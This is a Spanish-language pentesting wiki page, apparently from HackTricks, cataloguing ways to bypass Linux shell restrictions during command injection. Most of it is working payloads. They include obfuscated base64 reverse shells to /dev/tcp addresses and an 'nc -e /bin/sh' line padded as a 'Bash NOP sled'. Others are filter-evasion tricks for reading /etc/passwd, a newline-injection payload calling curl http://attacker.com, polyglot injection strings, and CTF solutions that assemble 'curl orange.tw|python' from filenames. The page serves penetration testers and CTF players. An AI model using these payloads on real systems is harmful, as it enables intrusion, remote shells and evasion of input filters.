# Bypass de restricciones de Linux

{{#include ../../../banners/hacktricks-training.md}}

## Bypasses de limitaciones comunes

Las colecciones de command-injection y evasión de WAF en PayloadsAllTheThings, la cheat sheet de Bo0oM y los dos artículos enlazados de Secjuice proporcionan contexto sobre las variaciones de sintaxis de shell de esta sección.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)</sup>

Para identificar un shell sink y confirmar la ejecución ciega, consulta [Command Injection](../../../pentesting-web/command-injection.md).

### Reverse Shell

```bash
# Double-Base64 payload
echo "echo $(echo 'bash -i >& /dev/tcp/10.10.14.8/4444 0>&1' | base64 | base64)|ba''se''6''4 -''d|ba''se''64 -''d|b''a''s''h" | sed 's/ /${IFS}/g'
# echo${IFS}WW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eE1DNHhNQzR4TkM0NEx6UTBORFFnTUQ0bU1Rbz0K|ba''se''6''4${IFS}-''d|ba''se''64${IFS}-''d|b''a''s''h
```

### Rev shell corto

```bash
#Trick from Dikline
#Get a rev shell with
(sh)0>/dev/tcp/10.10.10.10/443
#Then get the out of the rev shell executing inside of it:
exec >&0
```

### Bypass de rutas y palabras prohibidas

```bash
# Question mark binary substitution
/usr/bin/p?ng # /usr/bin/ping
nma? -p 80 localhost # /usr/bin/nmap -p 80 localhost

# Wildcard(*) binary substitution
/usr/bin/who*mi # /usr/bin/whoami

# Wildcard + local directory arguments
touch -- -la # -- stops processing options after the --
ls *
echo * #List current files and folders with echo and wildcard

# [chars]
/usr/bin/n[c] # /usr/bin/nc

# Quotes
'p'i'n'g # ping
"w"h"o"a"m"i # whoami
ech''o test # echo test
ech""o test # echo test
bas''e64 # base64

#Backslashes
\u\n\a\m\e \-\a # uname -a
/\b\i\n/////s\h

# $@
who$@ami #whoami

# Transformations (case, reverse, base64)
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi") #whoami -> Upper case to lower case
$(a="WhOaMi";printf %s "${a,,}") #whoami -> transformation (only bash)
$(rev<<<'imaohw') #whoami
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==) #base64

# Execution through $0
echo whoami|$0

# Uninitialized variables: A uninitialized variable equals to null (nothing)
cat$u /etc$u/passwd$u # Use the uninitialized variable without {} before any symbol
p${u}i${u}n${u}g # Equals to ping, use {} to put the uninitialized variables between valid characters

# New lines
p\
i\
n\
g # These 4 lines will equal to ping

# Fake commands
p$(u)i$(u)n$(u)g # Equals to ping but 3 errors trying to execute "u" are shown
w`u`h`u`o`u`a`u`m`u`i # Equals to whoami but 5 errors trying to execute "u" are shown

# Concatenation of strings using history
!-1 # This will be substitute by the last command executed, and !-2 by the penultimate command
mi # This will throw an error
whoa # This will throw an error
!-1!-2 # This will execute whoami
```

### Bypass de espacios prohibidos

```bash
# {form}
{cat,lol.txt} # cat lol.txt
{echo,test} # echo test

# IFS - Internal field separator, change " " for any other character ("]" in this case)
cat${IFS}/etc/passwd # cat /etc/passwd
cat$IFS/etc/passwd # cat /etc/passwd

# Put the command line in a variable and then execute it
IFS=];b=wget]10.10.14.21:53/lol]-P]/tmp;$b
IFS=];b=cat]/etc/passwd;$b # Using 2 ";"
IFS=,;`cat<<<cat,/etc/passwd` # Using cat twice
#  Other way, just change each space for ${IFS}
echo${IFS}test

# Using hex format
X=$'cat\x20/etc/passwd'&&$X

# Using tabs
echo "ls\x09-l" | bash

# Undefined variables and !
$u $u # This will be saved in the history and can be used as a space, please notice that the $u variable is undefined
uname!-1\-a # This equals to uname -a
```

### Evasión de la barra invertida y la barra inclinada

```bash
cat ${HOME:0:1}etc${HOME:0:1}passwd
cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
```

### Bypass de pipes

```bash
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)
```

### Bypass mediante codificación hexadecimal

```bash
echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"
cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`
abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat "$abc"
`echo $'cat\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'`
cat `xxd -r -p <<< 2f6574632f706173737764`
xxd -r -ps <(echo 2f6574632f706173737764)
cat `xxd -r -ps <(echo 2f6574632f706173737764)`
```

### Nombres de comandos sin letras mediante comillas octales

Las comillas ANSI-C `$'...'` de Bash decodifican escapes octales al construir una palabra de comando.<sup>[[7]](#references)</sup>

Por lo tanto, una lista de denegación de letras puede fallar si aún permite `$`, comillas simples, barras invertidas, dígitos y un separador de comandos. Esto no evita la validación de la entrada que se pasa como argumento de datos correctamente entrecomillado.<sup>[[13]](#references)</sup>

En esta prueba local, `:` representa el comando anterior y `\151\144` se decodifica como `id`.<sup>[[7]](#references)</sup> Los argumentos se pueden codificar como palabras separadas cuando hay un separador de palabras disponible.<sup>[[13]](#references)</sup>

```bash
:;$'\151\144'
```

### Bypass de IPs

```bash
# Decimal IPs
127.0.0.1 == 2130706433
```

### Exfiltración de datos basada en tiempo

```bash
time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
```

### Obtener caracteres de las variables de entorno

```bash
echo ${LS_COLORS:10:1} #;
echo ${PATH:0:1} #/
```

### Exfiltración de datos DNS

Para callbacks out-of-band, un servicio de tipo collaborator como Burp Collaborator puede hacer que una aplicación objetivo interactúe con un servidor externo; se conserva el enlace existente de [**pingb**](http://pingb.in) como navegación histórica, no como afirmación de disponibilidad actual.<sup>[[6]](#references)</sup>

### Builtins

En una shell restringida, los builtins disponibles son la superficie de comandos restante para estos ejemplos; Bash documenta sus comandos builtin y la gramática de ejecución.<sup>[[7]](#references)</sup> Idea de [**devploit**](https://twitter.com/devploit).\
Empieza con la navegación existente de [**shell builtins**](https://www.gnu.org/software/bash/manual/html_node/Shell-Builtin-Commands.html) y luego prueba las siguientes técnicas específicas de Bash:<sup>[[7]](#references)</sup>

```bash
# Get list of builtins
declare builtins

# In these cases PATH won't be set, so you can try to set it
PATH="/bin" /bin/ls
export PATH="/bin"
declare PATH="/bin"
SHELL=/bin/bash

# Hex
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")

# Input
read aaa; exec $aaa #Read more commands to execute and execute them
read aaa; eval $aaa

# Get "/" char using printf and env vars
printf %.1s "$PWD"
## Execute /bin/ls
$(printf %.1s "$PWD")bin$(printf %.1s "$PWD")ls
## To get several letters you can use a combination of printf and
declare
declare functions
declare historywords

# Read flag in current dir
source f*
flag.txt:1: command not found: CTF{asdasdasd}

# Read file with read
while read -r line; do echo $line; done < /etc/passwd

# Get env variables
declare

# Get history
history
declare history
declare historywords

# Disable special builtins chars so you can abuse them as scripts
[ #[: ']' expected
## Disable "[" as builtin and enable it as script
enable -n [
echo -e '#!/bin/bash\necho "hello!"' > /tmp/[
chmod +x [
export PATH=/tmp:$PATH
if [ "a" ]; then echo 1; fi # Will print hello!
```

### Polyglot command injection

```bash
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
```

### Bypass de posibles expresiones regulares

```bash
# A regex that only allow letters and numbers might be vulnerable to new line characters
1%0a`curl http://attacker.com`
```

### Bashfuscator

La siguiente invocación utiliza Bashfuscator, un framework de código abierto para ofuscar Bash; el enlace al repositorio en el comentario del código se conserva como referencia de navegación.<sup>[[8]](#references)</sup>

```bash
# From https://github.com/Bashfuscator/Bashfuscator
./bashfuscator -c 'cat /etc/passwd'
```

### RCE con 5 caracteres

Los siguientes dos ejemplos históricos de 5 caracteres se conservan como reproducciones de desafíos: el repositorio principal del desafío está disponible en [Orange Tsai’s repository](https://github.com/orangetw/My-CTF-Web-Challenges), mientras que el segundo enlace al write-up en el bloque de código es de navegación y no se verificó su disponibilidad actual.<sup>[[9]](#references)</sup>

```bash
# From the Orange Tsai BabyFirst Revenge challenge: https://github.com/orangetw/My-CTF-Web-Challenges#babyfirst-revenge
#Orange Tsai solution
## Step 1: generate `ls -t>g` to file "_" to be able to execute ls ordening names by cration date
http://host/?cmd=>ls\
http://host/?cmd=ls>_
http://host/?cmd=>\ \
http://host/?cmd=>-t\
http://host/?cmd=>\>g
http://host/?cmd=ls>>_

## Step2: generate `curl orange.tw|python` to file "g"
## by creating the necesary filenames and writting that content to file "g" executing the previous generated file
http://host/?cmd=>on
http://host/?cmd=>th\
http://host/?cmd=>py\
http://host/?cmd=>\|\
http://host/?cmd=>tw\
http://host/?cmd=>e.\
http://host/?cmd=>ng\
http://host/?cmd=>ra\
http://host/?cmd=>o\
http://host/?cmd=>\ \
http://host/?cmd=>rl\
http://host/?cmd=>cu\
http://host/?cmd=sh _
# Note that a "\" char is added at the end of each filename because "ls" will add a new line between filenames whenwritting to the file

## Finally execute the file "g"
http://host/?cmd=sh g


# Another solution from https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
# Instead of writing scripts to a file, create an alphabetically ordered the command and execute it with "*"
https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
## Execute tar command over a folder
http://52.199.204.34/?cmd=>tar
http://52.199.204.34/?cmd=>zcf
http://52.199.204.34/?cmd=>zzz
http://52.199.204.34/?cmd=*%20/h*

# Another curiosity if you can read files of the current folder
ln /f*
## If there is a file /flag.txt that will create a hard link
## to it in the current folder
```

### RCE con 4 caracteres

```bash
# In a similar fashion to the previous bypass this one just need 4 chars to execute commands
# it will follow the same principle of creating the command `ls -t>g` in a file
# and then generate the full command in filenames
# generate "g> ht- sl" to file "v"
'>dir'
'>sl'
'>g\>'
'>ht-'
'*>v'

# reverse file "v" to file "x", content "ls -th >g"
'>rev'
'*v>x'

# generate "curl orange.tw|python;"
'>\;\\'
'>on\\'
'>th\\'
'>py\\'
'>\|\\'
'>tw\\'
'>e.\\'
'>ng\\'
'>ra\\'
'>o\\'
'>\ \\'
'>rl\\'
'>cu\\'

# got shell
'sh x'
'sh g'
```

## Bypass de solo lectura/noexec/Distroless

Si estás dentro de un sistema de archivos con protecciones **de solo lectura y noexec**, o en una **imagen distroless**, el entorno impone restricciones de ejecución documentadas por Linux `mount(8)` y el proyecto Distroless; la página enlazada reúne técnicas para trabajar dentro de estas restricciones.<sup>[[11]](#references)[[12]](#references)</sup>

{{#ref}}
bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

## Bypass de chroot y otros jails

{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

## NOP sled de Bash basado en espacios ("Bashsledding")

Cuando una vulnerabilidad te permite controlar parcialmente un argumento que finalmente llega a `system()` o a otro shell, puede que no se conozca con certeza el desplazamiento del payload. Alan Cao y Will Tan describen un caso en un dispositivo integrado con restricciones, en el que se roció un payload de shell en la NVRAM mapeada en memoria y se antepusieron espacios.<sup>[[5]](#references)</sup>

Por lo tanto, puedes crear un *NOP sled para Bash* anteponiendo a tu comando real una secuencia larga de espacios o tabulaciones; Bash define los espacios y las tabulaciones como blancos que separan palabras en un comando simple.<sup>[[5]](#references)[[7]](#references)</sup>

```bash
# Payload sprayed into an environment variable / NVRAM entry
"                nc -e /bin/sh 10.0.0.1 4444"
# 16× spaces ───┘ ↑ real command
```

Si una cadena ROP (u otra primitiva de corrupción de memoria) pasa un puntero a una cadena de comandos que empieza en cualquier punto dentro del bloque de espacios, Bash puede analizar los espacios iniciales restantes hasta llegar al comando; en el exploit de router citado, esto permitió usar offsets de cadena inciertos.<sup>[[5]](#references)[[7]](#references)</sup>

Entre los casos de uso prácticos en objetivos embebidos con restricciones se incluyen:<sup>[[5]](#references)</sup>

1. **Bloques de configuración mapeados en memoria** (p. ej., NVRAM) a los que se puede acceder desde varios procesos.<sup>[[5]](#references)</sup>
2. Canales de payload en los que el atacante no puede escribir bytes NULL para alinear el payload (una adaptación general del problema de alineación).<sup>[[5]](#references)</sup>
3. Dispositivos embebidos con un entorno reducido de BusyBox `ash`/`sh`, que BusyBox documenta como applets para sistemas con recursos limitados.<sup>[[10]](#references)</sup>

> 🛠️  Combina esta técnica con gadgets ROP que llamen a `system()` en un laboratorio controlado; la investigación citada sobre routers demuestra esta combinación en hardware con restricciones.<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [PayloadsAllTheThings - Inyección de comandos](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection#exploits)
- [2] [Bo0oM - Guía rápida para evadir WAF](https://github.com/Bo0oM/WAF-bypass-Cheat-Sheet)
- [3] [Técnicas de evasión de Web Application Firewall (WAF) #2 - theMiddle](https://medium.com/secjuice/web-application-firewall-waf-evasion-techniques-2-125995f3e7b0)
- [4] [Técnicas de evasión de Web Application Firewall (WAF) #3 - theMiddle](https://www.secjuice.com/web-application-firewall-waf-evasion/)
- [5] [Alan Cao y Will Tan — Explotación de zero days en hardware abandonado – blog de Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [6] [Burp Collaborator - PortSwigger](https://portswigger.net/burp/documentation/desktop/tools/collaborator)
- [7] [bash(1) — página del manual de Linux](https://man7.org/linux/man-pages/man1/bash.1.html)
- [8] [Bashfuscator](https://github.com/Bashfuscator/Bashfuscator)
- [9] [My-CTF-Web-Challenges — Orange Tsai](https://github.com/orangetw/My-CTF-Web-Challenges)
- [10] [BusyBox](https://busybox.net/downloads/BusyBox.html)
- [11] [mount(8) — página del manual de Linux](https://man7.org/linux/man-pages/man8/mount.8.html)
- [12] [Distroless](https://github.com/GoogleContainerTools/distroless)
- [13] [Dojo CTF #36: informe de Shell Escape — YesWeHack](https://www.yeswehack.com/dojo/dojo-ctf-challenge-winners-36)
{{#include ../../../banners/hacktricks-training.md}}
